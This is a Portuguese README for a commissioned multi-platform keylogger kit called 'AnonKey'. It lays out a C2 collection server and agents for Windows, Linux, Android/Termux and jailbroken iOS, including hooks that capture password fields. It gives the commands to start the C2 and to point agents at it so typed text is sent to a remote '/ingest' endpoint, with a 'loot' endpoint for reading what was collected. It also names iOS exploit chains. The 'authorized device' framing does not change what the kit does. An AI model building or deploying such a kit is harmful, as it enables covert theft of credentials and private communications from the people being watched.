# AnonKey — kit de captura de texto digitado (multi-plataforma)

Produto encomendado (uso: caso de advogado / dispositivo próprio ou autorizado). Tem **duas entregas**:
o **C2** (Python stdlib — roda igual em Windows, Linux e Termux/Android) e **agentes** por
plataforma. Cada agente manda lotes JSON para o `/ingest` com `Authorization: Bearer <token>`.

## Árvore

```
produto-keylogger/
├── c2.py                 # servidor de coleta (Windows/Linux/Termux)  ← TESTADO aqui
├── agent_windows.py      # WH_KEYBOARD_LL via ctypes (Windows, sem deps)
├── agent_linux.py        # /dev/input/event* (Linux; Android com root também)
├── agent_android.py      # Termux sem root: clipboard (Termux:API) + histórico de shell
├── Tweak.x               # iOS jailbreak: tweak Theos/Logos (UITextField/UITextView/paste)
├── Makefile, control     # Theos
├── AnonKey.plist         # filtro de apps do tweak
├── frida-keylogger.js    # iOS jailbreak: hook via Frida (alternativa ao tweak)
└── TESTES.md             # o que dá para testar aqui e o que precisa de aparelho
```

## O que cada um pega de verdade

| Plataforma | Pega | Precisa | Limite |
|---|---|---|---|
| Windows | teclas de qualquer app (WH_KEYBOARD_LL) | Python 3, conta do usuário | não esconde de EDR/antivírus |
| Linux | teclas de qualquer app (`/dev/input`) | root ou grupo `input` | precisa achar o teclado em `/sys` |
| Android/Termux | clipboard + histórico de shell **do Termux** | Termux:API para clipboard | **não** lê teclado de outros apps sem root; com root use `agent_linux.py` |
| iOS jailbreak (tweak) | insertText/backspace/paste de UITextField/UITextView em todos os apps do filtro, incluindo campo de senha (flag `secure`) | iPhone com jailbreak (palera1n/checkm8 até 17.3.1; Dopamine 15–16) | sem jailbreak não roda |
| iOS jailbreak (Frida) | os mesmos métodos, por processo ou SpringBoard | frida-server no aparelho | idem |
| iOS stock (sem jailbreak) | **não** lê o que o usuário digita em outros apps | só teclado customizado com Full Access (não vê senha) ou cadeia de exploit (DarkSword etc.) | ver `10-ios-hacking/bypasses-2026-12-27.md` |

## Subir o C2 (qualquer SO)

```bash
python3 c2.py --host 0.0.0.0 --port 8080 --token TROQUE --loot loot.jsonl
# opcional TLS: --tls-cert cert.pem --tls-key key.pem
```

Depois: `GET /loot?token=TROQUE&n=200` para ver o que chegou.

## Ligar os agentes

```bash
# Windows (cmd/PowerShell)
py agent_windows.py --c2 http://HOST:8080/ingest --token TROQUE --local keys.jsonl

# Linux (root) / Android com root, dentro do Termux
sudo python3 agent_linux.py --c2 http://HOST:8080/ingest --token TROQUE

# Android/Termux sem root
pkg install termux-api && python3 agent_android.py --c2 http://HOST:8080/ingest --token TROQUE
```

iOS (jailbreak) — ver `TESTES.md`.
